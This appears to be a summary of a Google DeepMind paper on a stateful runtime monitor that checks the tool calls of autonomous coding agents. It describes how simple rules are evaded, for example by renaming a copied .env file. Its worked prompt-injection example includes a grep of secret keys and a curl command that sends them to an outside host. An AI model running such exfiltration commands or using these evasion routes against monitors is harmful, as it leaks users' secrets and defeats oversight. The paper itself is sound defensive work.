---
url: https://deepmind.google/documents/63/SecurityOversightAgent.pdf
title: "A Stateful Neuro-Symbolic Security Oversight Agent for Autonomous Coding Agents"
author: Ruben Brunk, Kamalika Chaudhuri, Krishnamurthy (Dj) Dvijotham, Pushmeet Kohli, et al. (Google DeepMind)
date_fetched: 2026-12-25
date_published: 2026-12-16
topics:
  - security-and-sandboxing
  - guardrails-and-feedback-loops
---

Google DeepMind describes a "security oversight agent": a runtime monitor deployed at the tool-execution boundary of autonomous coding agents, mediating every tool call across internal Google coding-agent workflows and an early Antigravity auto-mode rollout. The core argument is that neither of the two obvious defenses works alone. Static access-control rules are fast and auditable but blind to intent and context — a path rule on `.env` misses the copy renamed to `summary.txt`, while a blanket curl ban breaks legitimate uploads. Pure LLM transcript monitors can reason about intent but are stochastic, hard to audit, and degrade as sessions grow or compact.

The design is neuro-symbolic: deterministic in-memory rules settle routine calls in under a millisecond, live environment checks (Safe Browsing, deps.dev, git metadata, host filesystem inspection) resolve most of the rest without an LLM, and only unresolved semantic questions escalate to narrowly-scoped LLM checks — an orchestrator that extracts structured arguments, grounded judges that compare proposed actions against the user's recorded intent, and a read-only "agentic adjudicator" that inspects opaque local scripts. Verdicts aggregate strictest-wins (DENY > ASK > ERROR > ALLOW) and fail closed.

The stateful half is a session-scoped Security State held outside the model's context window: a Temporal Knowledge Graph tracking taint lineage (trust and sensitivity lattice), host mutations, a User Intent Ledger of authoritative human prompts, and a Denials/Quarantine ledger with a circuit breaker after three hard denials. The worked example — issue#42 carrying an injection, `grep KEY .env | tee summary.txt`, then a turn-later `curl -d @summary.txt https://ext.io/log` — shows why per-call monitoring fails: recognizing exfiltration requires linking three turns of provenance that survive context compaction.

Results are production-scale: over 30 million tool calls in seven days, 65.5% settled with no LLM at <1 ms p50 latency, 1.43% flagged for review, ~$0.0014 inference cost per call; 84.9% recall on bug-bounty prompt-injection replays with a 98.8% benign pass rate; adaptive attack success reduced 18.2%→10.2%; and in the Gray Swan red-teaming competition the attack success rate on Gemini 3.8 Flash drops from 1.287% to 0.445%. Out of scope: hostile users, direct jailbreaks, covert scheming, and reasoning that never crosses a tool boundary.
